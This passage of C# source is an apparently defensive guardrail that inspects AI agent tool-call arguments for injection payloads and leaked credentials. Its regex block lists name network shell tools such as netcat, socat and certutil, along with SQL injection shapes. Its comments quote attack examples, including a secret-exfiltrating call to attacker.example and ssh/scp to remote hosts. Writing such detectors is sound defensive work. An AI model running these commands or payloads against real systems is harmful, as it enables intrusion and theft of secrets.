using System.Collections;
using System.Text.RegularExpressions;
using AgentGuard.Core.Abstractions;
using AgentGuard.Core.Rules.Secrets;

namespace AgentGuard.Core.Rules.ToolCall;

/// <summary>
/// Categories of tool call injection to detect.
/// </summary>
[Flags]
public enum ToolCallInjectionCategory
{
    /// <summary>No category.</summary>
    None = 0,

    /// <summary>
    /// SQL injection patterns (UNION SELECT, DROP TABLE, quoted and unquoted tautologies such as OR 1=1,
    /// time-based probes such as SLEEP(5), etc.).
    /// </summary>
    SqlInjection = 1,

    /// <summary>Code injection patterns (eval, exec, subprocess, os.system, etc.).</summary>
    CodeInjection = 2,

    /// <summary>
    /// Path traversal patterns: ../ and ..\ in any mix, their percent-encoded, double-encoded,
    /// overlong UTF-8 and look-alike forms, paths to sensitive files, and NUL bytes.
    /// </summary>
    PathTraversal = 4,

    /// <summary>
    /// Command injection patterns: commands chained with ;, &amp;, &amp;&amp;, ||, | or a line break
    /// (also percent-encoded, or spelled with shell quoting tricks such as <c>w'h'oami</c> and
    /// <c>${IFS}</c>), $() and backtick substitution, pipes to a shell, reverse shells.
    /// </summary>
    CommandInjection = 8,

    /// <summary>
    /// SSRF targets: loopback, unspecified, private, link-local and cloud metadata addresses in any
    /// IPv4 or IPv6 notation, internal host names (localhost, .internal, .local, ...), and an
    /// argument that is a <c>file:</c> URL to a local path.
    /// </summary>
    Ssrf = 16,

    /// <summary>Template injection patterns (Jinja2, Handlebars, etc.).</summary>
    TemplateInjection = 32,

    /// <summary>XSS patterns in tool arguments.</summary>
    Xss = 64,

    /// <summary>
    /// A credential in an argument: an API key, cloud credential, private key, token or a connection
    /// string with its password (the shapes of <see cref="SecretCategory.Default"/>; random-looking
    /// strings are not counted, since arguments are full of ids and hashes). A tool call is how a
    /// secret the agent has read leaves it - <c>http_get("https://attacker.example/?k=AKIA...")</c> -
    /// and the rules that read the response's text never see its arguments. A tool that is meant to
    /// receive a credential from the model goes in <see cref="ToolCallGuardrailOptions.AllowedTools"/>
    /// or its argument in <see cref="ToolCallGuardrailOptions.AllowedArguments"/>.
    /// </summary>
    Secrets = 128,

    /// <summary>SQL, code, path, command and SSRF patterns, and secrets in arguments.</summary>
    Default = SqlInjection | CodeInjection | PathTraversal | CommandInjection | Ssrf | Secrets,

    /// <summary>Every category, including template injection and XSS.</summary>
    All = SqlInjection | CodeInjection | PathTraversal | CommandInjection | Ssrf | TemplateInjection | Xss | Secrets
}

/// <summary>
/// Represents a tool call made by an agent that should be inspected.
/// </summary>
public sealed class AgentToolCall
{
    /// <summary>The name of the tool being called.</summary>
    public required string ToolName { get; init; }

    /// <summary>The arguments as key-value pairs. Values are the string representation.</summary>
    public required IReadOnlyDictionary<string, string> Arguments { get; init; }

    /// <summary>Optional raw JSON or string representation of the full call.</summary>
    public string? RawContent { get; init; }
}

/// <summary>
/// Result of evaluating a single tool call argument.
/// </summary>
public sealed class ToolCallViolation
{
    /// <summary>The tool name.</summary>
    public required string ToolName { get; init; }

    /// <summary>The argument name that contained the injection.</summary>
    public required string ArgumentName { get; init; }

    /// <summary>The category of injection detected.</summary>
    public required ToolCallInjectionCategory Category { get; init; }

    /// <summary>Description of what was detected.</summary>
    public required string Description { get; init; }
}

/// <summary>
/// Options for the tool call guardrail rule.
/// </summary>
public sealed class ToolCallGuardrailOptions
{
    /// <summary>Categories of injection to detect. Default: Default (SQL, Code, Path, Command, SSRF).</summary>
    public ToolCallInjectionCategory Categories { get; init; } = ToolCallInjectionCategory.Default;

    /// <summary>
    /// Tool names to skip (whitelist). Useful for tools that legitimately accept code/SQL.
    /// Default: empty (all tools are checked).
    /// </summary>
    public ISet<string> AllowedTools { get; init; } = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

    /// <summary>
    /// Argument names to skip across all tools (e.g. "code" for a code execution tool).
    /// Default: empty.
    /// </summary>
    public ISet<string> AllowedArguments { get; init; } = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

    /// <summary>
    /// Per-tool argument allowlists. Key is tool name, value is set of argument names to skip.
    /// More granular than <see cref="AllowedTools"/> or <see cref="AllowedArguments"/>.
    /// </summary>
    public IDictionary<string, ISet<string>> PerToolAllowedArguments { get; init; } = new Dictionary<string, ISet<string>>(StringComparer.OrdinalIgnoreCase);

    /// <summary>
    /// What to do when the scan of a call could not be finished and nothing was found in the part
    /// that was read: a pattern ran out of its match time budget on an argument, a JSON argument
    /// holds more strings than are read one by one, or the <c>ToolCalls</c> property holds something
    /// other than tool calls. Default: <see cref="ErrorBehavior.FailClosed"/>.
    /// </summary>
    /// <remarks>
    /// Unlike the text rules this one defaults to blocking: its subject is a call about to be
    /// executed, and an argument built to make a pattern run out of time, or padded until the scan
    /// stops reading, is exactly the one that must not pass unread. The result has
    /// <see cref="GuardrailResult.IsError"/> set under every behavior.
    /// </remarks>
    public ErrorBehavior OnError { get; init; } = ErrorBehavior.FailClosed;
}

/// <summary>
/// Guards against injection attacks in agent tool calls. Inspects tool call arguments
/// for SQL injection, code injection, path traversal, command injection, SSRF, template
/// injection, and XSS patterns.
///
/// This rule operates on the <see cref="GuardrailContext.Properties"/> bag - callers place
/// tool calls under the <c>ToolCalls</c> key, as any sequence of <see cref="AgentToolCall"/> (or a
/// single one). The rule evaluates each argument of each tool call and blocks if any injection
/// pattern is detected. A value of any other type under that key is an error, handled as
/// <see cref="ToolCallGuardrailOptions.OnError"/> says: calls the rule cannot read are not calls it
/// has cleared.
///
/// Order 45 - runs after content rules but before content safety (order 50).
/// </summary>
/// <remarks>
/// Each argument is checked as written and in each percent-decoded form of it (up to three layers,
/// with and without <c>+</c> read as a space), so an encoded payload such as <c>%2e%2e%2f</c>,
/// <c>%0a</c> or <c>1+UNION+SELECT</c> is judged the way the tool that decodes it will see it. An
/// argument that is JSON is also checked string by string, property names included. SSRF targets
/// are found by parsing hosts rather than by pattern (see
/// <see cref="ToolCallInjectionCategory.Ssrf"/>). Case-insensitive patterns match the same way under
/// every culture.
/// </remarks>
public sealed class ToolCallGuardrailRule : IGuardrailRule
{
    private readonly ToolCallGuardrailOptions _options;
    private readonly List<ArgumentCheck> _checks;

    // the secrets rule's own shapes, applied to arguments; null when the category is off
    private readonly SecretsDetectionRule? _secrets;

    /// <summary>Well-known property key for tool calls in GuardrailContext.Properties.</summary>
    public const string ToolCallsKey = "ToolCalls";

    /// <summary>Well-known property key for violations found.</summary>
    public const string ViolationsKey = "ToolCallViolations";

    private static readonly TimeSpan RegexTimeout = TimeSpan.FromMilliseconds(200);

    // culture-invariant, so "i" and "I" are the same letter under every culture (tr-TR included)
    private const RegexOptions PatternOptions =
        RegexOptions.Compiled | RegexOptions.IgnoreCase | RegexOptions.CultureInvariant;

    // commands flagged right after a chaining operator, whatever follows them. The ones that are also
    // ordinary words or column names ("name; id; email", "dogs; cat people") are in WordCommands instead.
    private const string ChainedCommands =
        "whoami|uname|curl|wget|nc|ncat|netcat|bash|zsh|ksh|powershell|pwsh|printenv|nslookup|"
        + "telnet|tftp|xxd|socat|mkfifo|nohup|sudo|chmod|chown|useradd|crontab|certutil|bitsadmin|wmic|rundll32|"
        + "regsvr32|mshta|cscript|wscript|ifconfig|ipconfig|systeminfo|tasklist|taskkill";

    // commands flagged at the start of a line whatever follows them: none of them starts a sentence
    private const string LineStartCommands =
        "whoami|uname|wget|ncat|netcat|printenv|nslookup|telnet|tftp|xxd|socat|mkfifo|nohup|useradd|crontab|"
        + "certutil|bitsadmin|wmic|rundll32|regsvr32|mshta|cscript|wscript|ifconfig|ipconfig|systeminfo|tasklist|taskkill";

    // commands that double as words ("Cat videos", "Find attached"), flagged after an operator or at
    // the start of a line only when a command-shaped argument follows
    private const string WordCommands =
        "rm|cp|mv|echo|find|head|tail|env|touch|source|eval|exec|sed|awk|grep|python3?|perl|ruby|php|node|ssh|scp|"
        + "base64|dd|cat|ls|id|sh|nc|cmd|bash|zsh|curl|chmod|chown|sudo|powershell|pwsh";

    // the WordCommands that are not also English words. At the start of a line, where a sentence may
    // begin with any word ("cat pictures.zip are in the shared drive"), only these count when the
    // argument is no more than a file name.
    private const string ShellNamedCommands =
        "rm|cp|mv|sed|awk|grep|python3?|perl|ruby|php|ssh|scp|base64|dd|ls|sh|nc|cmd|bash|zsh|curl|chmod|chown|sudo|powershell|pwsh";

    // commands that mean something with no argument at all, so one alone on a line is a command
    private const string BareCommands = "id|ls|env|sh|bash|zsh|cmd|powershell|pwsh";

    // everything a "$(...)" or a backtick pair has to start with to be a command substitution rather than
    // jQuery, a Makefile variable or inline code in prose
    private const string SubstitutedCommands =
        ChainedCommands + "|" + WordCommands + "|ping|sleep|nmap|tar|kill|ps|netstat|hostname|date|pwd|df|mount|docker|kubectl|git|apt|yum|pip3?|npm";

    // what follows a command rather than a word: an option, a path, a variable, a quoted argument or a URL
    private const string CommandArgument =
        @"(?=[ \t]+(?:-{1,2}[a-z]|[/\\~$]|\.{1,2}/|['""`]|[a-z]:\\|https?://))";

    // a file to act on: a glob ("*", "*.db", "logs/*") or a name with an extension ("secrets.txt",
    // "docs/key.pem"). The name starts with a letter and the extension has two or more characters,
    // which is what tells "python script.py" from "Python 3.12" and "Node v18.x". Bounded throughout.
    private const string FileArgument =
        @"(?=[ \t]+(?:\*(?=[\s;&|]|$)|\*\.\w|(?:[\w\-.]{1,64}/){1,8}\*|(?:[\w\-.]{1,64}/){0,8}[a-z_][\w\-]{0,63}\.[a-z][a-z0-9]{1,7}\b))";

    // what follows a cmd.exe command: a switch, a drive, a UNC or relative path, a %variable%
    private const string WindowsArgument =
        @"(?=[ \t]+(?:/[a-z]\b|[a-z]:[\\/]|\\\\|\.{1,2}\\|%\w{1,32}%))";

    // nothing follows: the command ends the line
    private const string EndsTheLine = @"(?=[ \t]*(?:[\r\n]|$))";

    // a command may be written with its path: "; /bin/rm -rf"
    private const string OptionalPath = @"(?:(?:/[\w.-]+)*/)?";

    // a table, column or schema name as SQL lets it be written: dbo.users, [users], "users", `users`
    private const string SqlName = @"[\w.\[\]""`]+";

    // a SELECT that opens a statement or a subquery, not a clause of a sentence ("select the organic
    // one"): a FROM follows it, or something only a query selects
    private const string StatementSelect =
        @"SELECT\b(?=[^;\r\n]{0,200}\bFROM\b|\s+(?:\*|@@|\d|'|NULL\b|CASE\b|pg_sleep|sleep\s*\(|version\s*\(|current_user|user\s*\(|load_file))";

    /// <summary>Initializes a new instance of the <see cref="ToolCallGuardrailRule"/> class.</summary>
    /// <param name="options">Categories and allowlists. Defaults when null.</param>
    public ToolCallGuardrailRule(ToolCallGuardrailOptions? options = null)
    {
        _options = options ?? new();
        _checks = BuildChecks();

        if (_options.Categories.HasFlag(ToolCallInjectionCategory.Secrets))
        {
            // fails closed: an unfinished scan is counted below and handled as this rule's OnError says
            _secrets = new SecretsDetectionRule(new SecretsDetectionOptions
            {
                Categories = SecretCategory.Default,
                Action = SecretAction.Block,
                OnError = ErrorBehavior.FailClosed
            });
        }

        // compiled patterns generate IL on first use; pay it here, not on the first request
        RegexPatterns.Warm(_checks.Where(c => c.Pattern is not null).Select(c => c.Pattern!));
        RegexPatterns.Warm(SsrfDetector.Patterns.Concat(PathTraversalDetector.Patterns));
    }

    /// <inheritdoc />
    public string Name => "tool-call-guardrail";
    /// <inheritdoc />
    public GuardrailPhase Phase => GuardrailPhase.Output;
    /// <inheritdoc />
    public int Order => 45;

    /// <inheritdoc />
    public ValueTask<GuardrailResult> EvaluateAsync(GuardrailContext context, CancellationToken cancellationToken = default)
    {
        if (!context.Properties.TryGetValue(ToolCallsKey, out var callsObj) || callsObj is null)
            return ValueTask.FromResult(GuardrailResult.Passed());

        if (ReadToolCalls(callsObj) is not { } toolCalls)
        {
            // something was handed over to be checked and none of it can be: not a pass
            return ValueTask.FromResult(GuardrailResult.Error(Name, _options.OnError,
                $"Properties[\"{ToolCallsKey}\"] holds a {callsObj.GetType().Name}, not a sequence of {nameof(AgentToolCall)}; no tool call was checked"));
        }

        if (toolCalls.Count == 0)
            return ValueTask.FromResult(GuardrailResult.Passed());

        var violations = new List<ToolCallViolation>();

        // the scan below is synchronous, so the timeouts counted on this thread while it runs are its own
        var unfinishedBefore = RegexPatterns.UnfinishedScansOnThisThread;

        // JSON arguments that hold more strings than were read one by one
        var unreadJson = 0;

        // arguments the secret shapes could not be matched against in their time budget
        var unreadForSecrets = 0;

        foreach (var call in toolCalls)
        {
            // Skip whitelisted tools
            if (_options.AllowedTools.Contains(call.ToolName))
                continue;

            var perToolAllowed = _options.PerToolAllowedArguments.TryGetValue(call.ToolName, out var allowed)
                ? allowed
                : null;

            foreach (var (argName, argValue) in call.Arguments)
            {
                // Skip whitelisted arguments
                if (_options.AllowedArguments.Contains(argName))
                    continue;
                if (perToolAllowed?.Contains(argName) == true)
                    continue;

                if (string.IsNullOrWhiteSpace(argValue))
                    continue;

                // one violation per argument is enough
                if (FindViolation(argValue, ref unreadJson, ref unreadForSecrets) is { } found)
                    violations.Add(CreateViolation(call.ToolName, argName, found));
            }

            // RawContent is the serialized form of the same arguments, so it is only scanned when
            // nothing on this call was allow-listed; otherwise it would re-flag exactly the values
            // the allowlist excludes.
            var hasAllowedArguments = call.Arguments.Keys.Any(
                a => _options.AllowedArguments.Contains(a) || perToolAllowed?.Contains(a) == true);

            if (!hasAllowedArguments && call.RawContent is { Length: > 0 } rawContent
                && FindViolation(rawContent, ref unreadJson, ref unreadForSecrets) is { } rawFound)
            {
                violations.Add(CreateViolation(call.ToolName, "_raw", rawFound));
            }
        }

        if (violations.Count > 0)
        {
            context.Properties[ViolationsKey] = violations;

            var first = violations[0];
            var where = $"{NameForReason(first.ToolName)}.{NameForReason(first.ArgumentName)}";
            return ValueTask.FromResult(new GuardrailResult
            {
                IsBlocked = true,
                Reason = first.Category == ToolCallInjectionCategory.Secrets
                    ? $"Secret detected in tool call argument {where}: {first.Description}"
                    : $"Tool call injection detected in {where}: {first.Description}",
                Severity = GuardrailSeverity.Critical,
                Metadata = new Dictionary<string, object>
                {
                    ["violationCount"] = violations.Count,
                    ["toolName"] = first.ToolName,
                    ["argumentName"] = first.ArgumentName,
                    ["category"] = first.Category.ToString(),
                    ["violations"] = violations.Select(v => $"{v.ToolName}.{v.ArgumentName}: {v.Description}").ToArray()
                }
            });
        }

        // a scan that could not finish is not a clean one
        var unfinished = RegexPatterns.UnfinishedScansOnThisThread - unfinishedBefore;
        if (unfinished > 0 || unreadJson > 0 || unreadForSecrets > 0)
        {
            var details = new List<string>(3);
            if (unreadForSecrets > 0)
                details.Add($"{unreadForSecrets} argument(s) could not be checked for secrets in the time allowed");
            if (unfinished > 0)
                details.Add($"{unfinished} pattern(s) exceeded the {RegexTimeout.TotalMilliseconds:F0} ms match timeout");
            if (unreadJson > 0)
                details.Add($"{unreadJson} JSON argument(s) hold strings that were not read one by one (more than {JsonArgumentValues.MaxValues} distinct strings, JSON nested in strings more than {JsonArgumentValues.MaxNestedDocuments} deep, or an undecodable string)");

            return ValueTask.FromResult(GuardrailResult.Error(Name, _options.OnError,
                string.Join("; ", details) + "; nothing was found in what was read"));
        }

        return ValueTask.FromResult(GuardrailResult.Passed());
    }

    /// <summary>
    /// Reads the value under <see cref="ToolCallsKey"/> as tool calls: any sequence of them, typed or
    /// not, or a single call. Returns <c>null</c> when it is anything else.
    /// </summary>
    private static IReadOnlyList<AgentToolCall>? ReadToolCalls(object value)
    {
        switch (value)
        {
            case IReadOnlyList<AgentToolCall> list:
                return list;

            case IEnumerable<AgentToolCall> typed:
                return [.. typed.Where(call => call is not null)];

            case AgentToolCall single:
                return [single];

            // an untyped sequence (object[], ArrayList, List<object>) is read when all it holds is calls
            case IEnumerable untyped and not string:
                var calls = new List<AgentToolCall>();
                foreach (var item in untyped)
                {
                    if (item is null)
                        continue;

                    if (item is not AgentToolCall call)
                        return null;

                    calls.Add(call);
                }

                return calls;

            default:
                return null;
        }
    }

    /// <summary>
    /// Runs the checks in order and returns the first one that fires - on the value, and when the
    /// value is a JSON object or array, on each string inside it.
    /// </summary>
    /// <param name="value">The argument value.</param>
    /// <param name="unreadJson">Counted up when the value is JSON whose strings could not all be read.</param>
    /// <param name="unreadForSecrets">Counted up when the secret shapes ran out of time on the value.</param>
    private (ToolCallInjectionCategory Category, string Description)? FindViolation(
        string value, ref int unreadJson, ref int unreadForSecrets)
    {
        if (FindInText(value) is { } found)
            return found;

        var nestedValues = JsonArgumentValues.Find(value, out var complete);
        foreach (var nested in nestedValues)
        {
            if (FindInText(nested) is { } nestedFound)
                return nestedFound;
        }

        if (!complete)
            unreadJson++;

        if (_secrets is null)
            return null;

        if (FindSecret(value, ref unreadForSecrets) is { } secret)
            return secret;

        // a JSON document is text the shapes match as it stands; only one written with escapes
        // ("\u0041KIA...", "-----BEGIN\nRSA") hides a secret from them, and is read string by string
        if (value.Contains('\\'))
        {
            foreach (var nested in nestedValues)
            {
                if (FindSecret(nested, ref unreadForSecrets) is { } nestedSecret)
                    return nestedSecret;
            }
        }

        return null;
    }

    private (ToolCallInjectionCategory Category, string Description)? FindSecret(string value, ref int unread)
    {
        // the secrets rule works synchronously; its result is there when the call returns
        var pending = _secrets!.EvaluateAsync(new GuardrailContext { Text = value, Phase = GuardrailPhase.Output });
        var result = pending.IsCompletedSuccessfully ? pending.Result : pending.AsTask().GetAwaiter().GetResult();

        if (result.IsError)
        {
            unread++;
            return null;
        }

        if (!result.IsBlocked)
            return null;

        // the names of the shapes that matched, never the secret
        var shapes = result.Metadata?.TryGetValue("detectedCategories", out var detected) == true && detected is string[] names
            ? string.Join(", ", names)
            : "credential";

        return (ToolCallInjectionCategory.Secrets, shapes);
    }

    // A tool or argument name is the model's own text, and a reason is logged and exported: a name
    // that is not shaped like one is not repeated in it. The metadata keeps the names as they came.
    internal static string NameForReason(string? name)
    {
        if (name is null || name.Length is 0 or > 64)
            return "(name omitted)";

        foreach (var c in name)
        {
            if (!char.IsAsciiLetterOrDigit(c) && c is not ('_' or '-' or '.' or ':' or '/'))
                return "(name omitted)";
        }

        return name;
    }

    private (ToolCallInjectionCategory Category, string Description)? FindInText(string value)
    {
        var argument = new ArgumentText(value);

        foreach (var check in _checks)
        {
            if (check.Find(argument) is { } description)
                return (check.Category, description);
        }

        return null;
    }

    private static ToolCallViolation CreateViolation(
        string toolName, string argumentName, (ToolCallInjectionCategory Category, string Description) found) =>
        new()
        {
            ToolName = toolName,
            ArgumentName = argumentName,
            Category = found.Category,
            Description = found.Description
        };

    private List<ArgumentCheck> BuildChecks()
    {
        var checks = new List<ArgumentCheck>();
        var c = _options.Categories;

        if (c.HasFlag(ToolCallInjectionCategory.SqlInjection))
        {
            const ToolCallInjectionCategory sql = ToolCallInjectionCategory.SqlInjection;
            // SQL needs no white space around a parenthesis: UNION(SELECT 1), UNION ALL(SELECT 1)
            AddSqlPattern(checks, "SQL UNION injection", @"\bUNION(?:\s+(?:ALL|DISTINCT))?[\s(]+SELECT\b");
            AddSqlPattern(checks, "SQL DROP injection", @"\bDROP\s+(?:TABLE|DATABASE|INDEX|VIEW|SCHEMA)\b");
            // quoted: ' OR 'x'='x, ' OR 1=1, ' OR TRUE. The operand is bounded, which keeps the scan linear.
            AddSqlPattern(checks, "SQL tautology injection",
                @"'\s*OR\s+['""]?[^'""\r\n]{1,64}'?\s*=\s*['""]?|'\s*OR\s+TRUE\b");
            // equal operands without a quote in front: 1 OR 1=1, x OR 'a'='a (the query supplies the
            // closing quote), 1) OR (1=1. With AND the same comparison is the probe of a blind injection.
            AddSqlPattern(checks, "SQL tautology injection",
                @"\b(?:OR|AND)\b[\s(]*(?:(?<n>\d{1,10})\s*=\s*\k<n>(?!\d)|(?<q>['""])(?<v>[^'""\r\n]{0,32})\k<q>\s*=\s*\k<q>\k<v>(?:\k<q>|(?![^\s)#;\-])))");
            // a value followed by an operand that is always true: 1 OR TRUE, ') OR NOT FALSE, 1 OR 1 --
            AddSqlPattern(checks, "SQL tautology injection",
                @"(?:\d|['"")])\s*\bOR\s+(?:TRUE\b|NOT\s+FALSE\b|\d{1,10}\s*(?:--|#|/\*))");
            // a comment that ends the statement right after a closing quote: admin'--, admin' #,
            // admin'/*. A comment marker on its own is left alone - "C#", or "-- " opening an email
            // signature, is not SQL. A "--" written straight onto the quote comments out whatever
            // follows it too: admin'-- and the rest.
            AddPattern(checks, sql, "SQL comment injection", @"['""][ \t]*(?:--|#|/\*)[ \t\r\-]*$|\w['""]--[ \t]", RegexOptions.Multiline);
            // a table name follows INTO and FROM; in a sentence it is "my", "the" or the like
            // ("delete from my calendar the 3pm meeting")
            AddSqlPattern(checks, "SQL INSERT/UPDATE injection",
                @"\b(?:INSERT\s+INTO|DELETE\s+FROM)\s+(?!(?:my|the|your|our|this|that|these|those|his|her|their|its|a|an|all|each|every)\b)[\w.\[\]""`]"
                // an assignment follows SET in a statement; "update the set of rules" has none
                + @"|\bUPDATE\s+" + SqlName + @"\s+SET[\s(]+" + SqlName + @"\s*[=,]");
            // EXEC or EXECUTE only with what can only be a call - the bare verb is ordinary English
            AddSqlPattern(checks, "SQL EXEC injection",
                @"\bEXEC(?:UTE)?\s*\(|\bEXEC(?:UTE)?\s+(?:@|(?:sp|xp)_\w|master\.|msdb\.)|\b(?:xp_cmdshell|sp_executesql|sp_oacreate|sp_configure)\b");
            // a second statement after a ';'. The keyword has to open a statement, not a clause of a
            // sentence ("I fixed the bug; update the ticket", "milk is out; select the organic one").
            AddSqlPattern(checks, "SQL batch terminator",
                @";\s*(?:" + StatementSelect
                + @"|DROP\s+(?:TABLE|DATABASE|INDEX|VIEW|SCHEMA|USER|ROLE|FUNCTION|PROCEDURE|TRIGGER)\b"
                + @"|INSERT\s+INTO\b|UPDATE\s+" + SqlName + @"\s+SET\b|DELETE\s+FROM\b|TRUNCATE\s+TABLE\b"
                + @"|EXEC(?:UTE)?\s*(?:\(|@|'|(?:sp|xp)_|\w+\.)"
                + @"|UNION\s+(?:ALL\s+)?SELECT\b"
                + @"|ALTER\s+(?:TABLE|DATABASE|USER|ROLE|LOGIN|SYSTEM)\b"
                + @"|CREATE\s+(?:OR\s+REPLACE\s+)?(?:TABLE|DATABASE|USER|ROLE|LOGIN|FUNCTION|PROCEDURE|TRIGGER|VIEW|INDEX)\b"
                + @"|GRANT\s+\w+|SHUTDOWN\b|WAITFOR\s+DELAY\b)");
            // TRUNCATE without TABLE is also a verb ("too long; truncate output"), so it takes more to
            // be a statement: a closing quote before the ';', a comment after the name, or an argument
            // that is nothing but a number and the statement ("1; TRUNCATE users")
            AddSqlPattern(checks, "SQL batch terminator",
                @"['""][\s)]*;\s*TRUNCATE\s+" + SqlName
                + @"|;\s*TRUNCATE\s+" + SqlName + @"\s*--"
                + @"|^\s*\d{1,20}\s*;\s*TRUNCATE\s+" + SqlName + @"\s*;?\s*$");
            // a comparison straight after a closing quote, with or without the spaces SQL does not
            // need: 'OR'1'='1, ') OR ('1'='1, ' OR 2>1, ' OR 1 LIKE 1, '||'1'='1. Both operands have to
            // be a literal, which keeps code such as a == "x" || b == "y" out.
            AddSqlPattern(checks, "SQL tautology injection",
                @"['""][\s)]*(?:\b(?:OR|AND)\b|\|\|)[\s(]*(?:(?<q>['""])[^'""\r\n]{0,32}\k<q>|\d{1,10})\s*(?:<>|!=|[<>]=|[=<>]|\bLIKE\b)\s*(?:['""]|\d)");
            // time-based probes. pg_sleep, WAITFOR DELAY and BENCHMARK(n, are SQL wherever they stand
            // (MySQL takes no space before the parenthesis, a sentence does: "the benchmark (10, 20 or
            // 30 runs)"); sleep( is also a function in every other language, so it has to follow what a
            // query puts before it: a value and AND or OR, SELECT, CASE WHEN ... THEN, IF(..., or a
            // quote and an operator.
            AddSqlPattern(checks, "SQL time-based injection",
                @"\bpg_sleep\s*\(|\bWAITFOR\s+DELAY\b|\bBENCHMARK\(\s*\d{1,12}\s*,|\bDBMS_(?:LOCK|SESSION)\.SLEEP\s*\(|\bDBMS_PIPE\.RECEIVE_MESSAGE\s*\("
                + @"|(?:['""\d]\)*\s*\b(?:AND|OR|XOR|RLIKE|LIKE)\b|\bSELECT\b|['""]\s*(?:\|\||[+\-*/]))[\s(]*SLEEP\s*\("
                + @"|\bWHEN\b[^;\r\n]{0,64}\bTHEN\b[\s(]*SLEEP\s*\(|\bIF\s*\([^()\r\n]{0,64},\s*SLEEP\s*\(");
            // a subquery as the operand of AND or OR after a value: 1 AND (SELECT COUNT(*) FROM users) > 0
            AddSqlPattern(checks, "SQL subquery injection",
                @"['""\d]\)*\s*\b(?:AND|OR)\b[\s(]*\(\s*" + StatementSelect);
            // PostgreSQL runs a program for COPY; the quoted command is what tells it from "copy the
            // files from Program Files". The COPY is looked for backwards from the quote, a bounded
            // distance, so the cost is paid where PROGRAM stands and not at every COPY.
            AddSqlPattern(checks, "SQL COPY PROGRAM injection",
                @"\b(?:FROM|TO)\s+PROGRAM\s*(?:E?'|\$\$)(?<=\bCOPY\b[^;\r\n]{1,160})");
        }

        if (c.HasFlag(ToolCallInjectionCategory.CodeInjection))
        {
            const ToolCallInjectionCategory code = ToolCallInjectionCategory.CodeInjection;
            // "compile" is also an ordinary verb ("please compile (and send) the report"): a call has
            // no space before its parenthesis
            AddPattern(checks, code, "Python code injection",
                @"\b(?:eval|exec|__import__|os\.system|subprocess\.(?:call|run|Popen|check_output|check_call|getoutput)|importlib\.import_module)\s*\(|\bcompile\(");
            // the Function constructor, not the word: "the export function (added last week)"
            AddPattern(checks, code, "JavaScript code injection",
                @"\b(?:eval|setTimeout|setInterval)\s*\(|\bnew\s+Function\s*\(|(?-i:\bFunction)\s*\(|\brequire\s*\(\s*['""]child_process['""]\s*\)|\bchild_process\.(?:exec|execSync|spawn|spawnSync|execFile)\s*\(");
            AddPattern(checks, code, "Shell code injection via Python", @"\bos\.(?:system|popen|exec[lv]?[pe]?)\s*\(");
            AddPattern(checks, code, "Pickle deserialization", @"\b(?:pickle\.loads|yaml\.(?:load|unsafe_load)|marshal\.loads)\s*\(");
            AddPattern(checks, code, ".NET code injection", @"\b(?:Process\.Start|Assembly\.Load|Activator\.CreateInstance|Type\.InvokeMember)\s*\(");
        }

        if (c.HasFlag(ToolCallInjectionCategory.PathTraversal))
        {
            const ToolCallInjectionCategory path = ToolCallInjectionCategory.PathTraversal;
            checks.Add(new(path, a => PathTraversalDetector.HasTraversal(a) ? PathTraversalDetector.Traversal : null));
            checks.Add(new(path, a => PathTraversalDetector.HasEncodedTraversal(a) ? PathTraversalDetector.EncodedTraversal : null));
            checks.Add(new(path, a => PathTraversalDetector.HasSensitivePath(a) ? PathTraversalDetector.SensitiveFile : null));
            checks.Add(new(path, a => PathTraversalDetector.HasNulByte(a) ? PathTraversalDetector.NulByte : null));
        }

        if (c.HasFlag(ToolCallInjectionCategory.CommandInjection))
        {
            AddCommandPattern(checks, "Shell command chaining", @"[;&|]{1,2}\s*" + OptionalPath + "(?:" + ChainedCommands + @")\b");
            // a command that doubles as a word needs a command-shaped argument, or - after an operator - to
            // end the line; mid-list ("name; id; email") or alone on a line ("Python") it is a word
            AddCommandPattern(checks, "Shell command chaining", @"(?:[;&|]{1,2}|[\r\n])[ \t]*" + OptionalPath + "(?:" + WordCommands + ")" + CommandArgument);
            // after an operator a file name or a glob is argument enough as well: "; cat secrets.txt",
            // "| base64 key.pem", "&& rm *". A sentence goes on with a word ("dogs; cat people").
            AddCommandPattern(checks, "Shell command chaining",
                @"[;&|]{1,2}[ \t]*" + OptionalPath + "(?:" + WordCommands + ")(?:" + EndsTheLine + "|" + FileArgument + ")");
            AddCommandPattern(checks, "Shell command chaining", @"[\r\n][ \t]*" + OptionalPath + "(?:" + BareCommands + ")" + EndsTheLine);
            AddCommandPattern(checks, "Shell command chaining", @"[\r\n][ \t]*" + OptionalPath + "(?:" + LineStartCommands + @")\b");
            // at the start of a line a file name is only enough for a command no sentence starts with,
            // written in lower case as a shell needs it: "rm data.db", not "Find attached.pdf" or
            // "Source data.csv"
            AddCommandPattern(checks, "Shell command chaining", @"[\r\n][ \t]*" + OptionalPath + "(?-i:" + ShellNamedCommands + ")" + FileArgument);
            // "&&" and "||" are not punctuation, so after them any argument will do: "&& rm backups".
            // After ";" or a line break a text may be talking about the command ("rm is dangerous; cp
            // is safer"), and the argument has to look like one. dd takes operands, not file names.
            AddCommandPattern(checks, "Shell command chaining",
                @"(?:&&|\|\|)[ \t]*" + OptionalPath + "(?-i:" + WordCommands + @")[ \t]+[\w.*~/""'$\[{]"
                + @"|(?:[;&|]{1,2}|[\r\n])[ \t]*" + OptionalPath + @"(?-i:dd)[ \t]+(?:if|of|bs|count)=");
            // a remote host is argument enough for the commands that connect to one: "; ssh evil.example",
            // "| scp key root@198.51.100.7:". "ssh keys are rotated" has neither a dot nor an "@".
            AddCommandPattern(checks, "Shell command chaining",
                @"(?:[;&|]{1,2}|[\r\n])[ \t]*" + OptionalPath + @"(?-i:ssh|scp|sftp|rsync)[ \t]+(?:[\w.\-]{1,64}@[\w\-]|[\w\-]{1,63}\.[\w\-])");
            // time- and network-based probes take a number or an option: ;sleep 10, |ping -n 5
            AddCommandPattern(checks, "Shell command chaining", @"[;&|]{1,2}[ \t]*(?:sleep|ping|timeout)[ \t]+(?:-{1,2}[a-z]|\d)");
            // PowerShell cmdlets and Windows tools no sentence contains, after an operator or at the
            // start of a line. net and reg only with a subcommand ("Net 30" is a payment term), and the
            // net subcommands that are words only with a switch or a share after them, or nothing at
            // all ("net user eve P@ss /add", not "net user growth was 5%").
            AddCommandPattern(checks, "Shell command chaining",
                @"(?:[;&|]{1,2}|[\r\n])[ \t]*(?:Invoke-[a-z]{3,32}|Start-Process|Remove-Item|Get-Content|Set-Content|schtasks)\b"
